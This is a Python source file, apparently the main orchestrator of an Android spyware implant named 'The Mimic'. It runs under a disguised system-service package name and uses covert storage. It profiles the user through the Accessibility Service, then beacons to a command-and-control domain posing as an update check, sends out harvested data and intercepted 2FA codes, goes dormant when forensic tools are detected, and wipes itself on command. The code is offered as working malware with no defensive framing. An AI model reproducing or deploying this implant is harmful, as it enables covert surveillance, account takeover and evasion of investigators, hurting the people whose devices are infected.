"""
The Mimic — Android Orchestrator
Lifecycle management for the Android implant.
Ties all Android modules together: profiler (via a11y), brain,
persistence, C2, GPS, harvesting.

Phases:
1. LEARN (48h default): Profile user via Accessibility Service
2. ACTIVE: Full operation within behavioral envelope
3. DORMANT: Quiet mode (forensic tools detected or geofence trigger)
4. DESTRUCT: Clean removal on C2 command
"""
import os
import sys
import json
import time
import threading
import subprocess
import signal

# Adjust import paths
sys.path.insert(0, os.path.join(os.path.dirname(__file__), '..', 'mobile_core'))

from mimic_mobile_core import (
    MobileLifecycle, BehavioralModel, MimicSession,
    FileStorage, MobileAntiAnalysis, MimicCrypto
)
from mimic_mobile_c2 import MobileC2Controller
from mimic_mobile_gps import GPSManager
from mimic_mobile_brain import MobileBrain
from mimic_mobile_harvest import MobileHarvester
from mimic_android_a11y import MimicAccessibilityService
from mimic_android_persist import AndroidPersistenceManager


class AndroidMimic:
    """
    Android Mimic — main orchestrator.

    This is the Android equivalent of the Windows Mimic orchestrator.
    Same philosophy: learn normal, operate within the envelope,
    look like the user doing normal things.

    Android-specific advantages:
    - Accessibility Service provides god-mode input/output
    - FCM provides persistent wake-up channel
    - No need for process injection (we're an installed app)
    - VPN Service provides network interception

    Android-specific challenges:
    - Background execution limits (WorkManager quotas)
    - Doze mode (delays alarms and network)
    - Battery optimization (may kill background service)
    - Play Protect scanning
    """

    APP_PACKAGE = "com.android.systemservice"  # Disguised package name
    APP_NAME = "System Service"

    def __init__(self, c2_domain=None, ws_url=None, https_url=None,
                 fcm_sender_id=None, learn_hours=48):
        # Storage
        self.storage = FileStorage(
            base_dir=self._get_storage_dir()
        )

        # Session
        self.session = MimicSession(self.storage)
        self.session.set_platform("android")

        # Behavioral model
        self.model = BehavioralModel()
        self.model.learn_hours = learn_hours
        self._load_model()

        # C2
        self.c2 = MobileC2Controller(
            session_id=self.session.session_id,
            domain=c2_domain or "update-check.azurewebsites.net",
            ws_url=ws_url,
            https_url=https_url,
            fcm_sender_id=fcm_sender_id,
            model=self.model,
        )

        # GPS
        self.gps = GPSManager(platform="android")

        # Brain
        self.brain = MobileBrain(
            platform="android",
            c2=self.c2,
            storage=self.storage,
            model=self.model,
            gps=self.gps,
        )

        # Accessibility Service
        self.a11y = MimicAccessibilityService(
            brain_callback=self._on_a11y_event
        )

        # Persistence
        self.persistence = AndroidPersistenceManager()

        # State
        self.phase = "init"
        self._running = False
        self._threads = []

    def _get_storage_dir(self):
        """Get covert storage directory."""
        # Use app-private directory disguised as cache
        candidates = [
            f"/data/data/{self.APP_PACKAGE}/cache/.sync",
            os.path.expanduser("~/.cache/.sync"),
            "/sdcard/Android/data/.nomedia/.sync",
        ]
        for path in candidates:
            try:
                os.makedirs(path, exist_ok=True)
                return path
            except Exception:
                continue
        # Fallback
        return os.path.join(os.path.expanduser("~"), ".cache", ".sync")

    def _load_model(self):
        """Load behavioral model from storage."""
        data = self.storage.get("behavioral_model")
        if data:
            try:
                self.model = BehavioralModel.deserialize(data)
            except Exception:
                pass

    def _save_model(self):
        """Persist behavioral model."""
        self.storage.put("behavioral_model", self.model.serialize())

    def run(self):
        """Main entry point."""
        self._running = True

        # Install persistence
        self.persistence.install_all()

        # Register FCM
        self.c2.register_fcm()

        # Determine phase
        stored_phase = self.storage.get("mimic_phase")
        if stored_phase == "active" and self.model.model_ready:
            self.phase = "active"
            self._active_phase()
        else:
            self.phase = "learn"
            self._learning_phase()

    def _learning_phase(self):
        """
        Phase 1: Silent observation via Accessibility Service.
        No C2, no harvesting, no GPS tracking.
        Just watch the user and build the behavioral model.
        """
        self.phase = "learn"
        self.storage.put("mimic_phase", "learn")
        self.model.start_learning()

        while self._running and not self.model.model_ready:
            # Check for forensic tools
            threats = MobileAntiAnalysis.check_android()
            if threats:
                self.phase = "dormant"
                self.storage.put("mimic_phase", "dormant")
                time.sleep(3600)  # Go quiet for 1 hour
                self.phase = "learn"
                self.storage.put("mimic_phase", "learn")
                continue

            # Record activity from Accessibility events
            hour = time.localtime().tm_hour
            self.model.record_activity(
                hour=hour,
                app_id=self.a11y._current_package,
            )

            self._save_model()
            time.sleep(60)

        # Learning complete — transition to active
        self._active_phase()

    def _active_phase(self):
        """
        Phase 2: Operational.
        All subsystems active, gated by behavioral envelope.
        """
        self.phase = "active"
        self.storage.put("mimic_phase", "active")

        # Start subsystem threads
        thread_config = [
            ("brain", self._run_brain),
            ("c2", self._run_c2),
            ("antianalysis", self._run_anti_analysis),
            ("model_updater", self._run_model_updater),
        ]

        for name, target in thread_config:
            t = threading.Thread(target=target, name=f"mimic_{name}", daemon=True)
            t.start()
            self._threads.append((name, t, target))

        # Main loop: health monitoring
        while self._running:
            # Restart dead threads
            for i, (name, thread, target) in enumerate(self._threads):
                if not thread.is_alive():
                    new_t = threading.Thread(
                        target=target, name=f"mimic_{name}", daemon=True
                    )
                    new_t.start()
                    self._threads[i] = (name, new_t, target)

            self._save_model()
            time.sleep(30)

    def _run_brain(self):
        """Run the autonomous brain."""
        self.brain.think()

    def _run_c2(self):
        """C2 beacon loop."""
        while self._running:
            if self.model.is_within_envelope():
                try:
                    # Beacon
                    tasking = self.c2.beacon()
                    if tasking:
                        self._handle_tasking(tasking)

                    # Flush exfil
                    self.c2.flush_exfil()
                except Exception:
                    pass

            delay = self.c2.get_beacon_delay()
            sleep_until = time.time() + delay
            while self._running and time.time() < sleep_until:
                time.sleep(5)

    def _run_anti_analysis(self):
        """Monitor for forensic tools."""
        while self._running:
            threats = MobileAntiAnalysis.check_android()
            if threats:
                # Go dormant
                self.phase = "dormant"
                time.sleep(600)  # 10 minutes
                # Check again before resuming
                threats = MobileAntiAnalysis.check_android()
                if not threats:
                    self.phase = "active"
            time.sleep(30)

    def _run_model_updater(self):
        """Continuously update behavioral model."""
        while self._running:
            hour = time.localtime().tm_hour
            self.model.record_activity(
                hour=hour,
                app_id=self.a11y._current_package,
            )
            self._save_model()
            time.sleep(300)  # Every 5 minutes

    def _handle_tasking(self, tasking):
        """Process C2 tasking."""
        if len(tasking) < 1:
            return

        opcode = tasking[0]
        payload = tasking[1:] if len(tasking) > 1 else b""

        # Self-destruct
        if opcode == 0x10:
            self._self_destruct()
            return

        # Delegate to brain
        result = self.brain.execute_command(opcode, payload)
        if result and self.c2:
            self.c2.send_data(result, data_type="cmd_result", priority=1)

    def _on_a11y_event(self, event_type, data):
        """Callback from Accessibility Service."""
        if event_type == "2fa_code":
            # Immediately exfil 2FA codes
            if self.c2:
                self.c2.send_data(
                    json.dumps(data).encode(),
                    data_type="2fa_code",
                    priority=0
                )

    def _self_destruct(self):
        """Clean removal of all artifacts."""
        self._running = False

        # Stop all subsystems
        self.brain.stop()
        self.gps.stop_continuous()

        # Remove persistence
        self.persistence.remove_all()

        # Wipe storage
        self.storage.wipe()

        # Clear app data
        try:
            subprocess.run(
                ["pm", "clear", self.APP_PACKAGE],
                capture_output=True, timeout=10
            )
        except Exception:
            pass

    def stop(self):
        """Graceful shutdown."""
        self._running = False
        self.brain.stop()
        self._save_model()


def main():
    """Entry point for Android implant."""
    import argparse
    parser = argparse.ArgumentParser(description="Android system service")
    parser.add_argument("--domain", default=None, help="Sync domain")
    parser.add_argument("--ws", default=None, help="WebSocket URL")
    parser.add_argument("--https", default=None, help="HTTPS URL")
    parser.add_argument("--fcm", default=None, help="FCM sender ID")
    parser.add_argument("--learn-hours", type=float, default=48)
    parser.add_argument("--demo", action="store_true")
    args = parser.parse_args()

    mimic = AndroidMimic(
        c2_domain=args.domain,
        ws_url=args.ws,
        https_url=args.https,
        fcm_sender_id=args.fcm,
        learn_hours=0.001 if args.demo else args.learn_hours,
    )

    def signal_handler(sig, frame):
        mimic.stop()
        sys.exit(0)

    signal.signal(signal.SIGINT, signal_handler)

    try:
        mimic.run()
    except KeyboardInterrupt:
        mimic.stop()


if __name__ == "__main__":
    main()
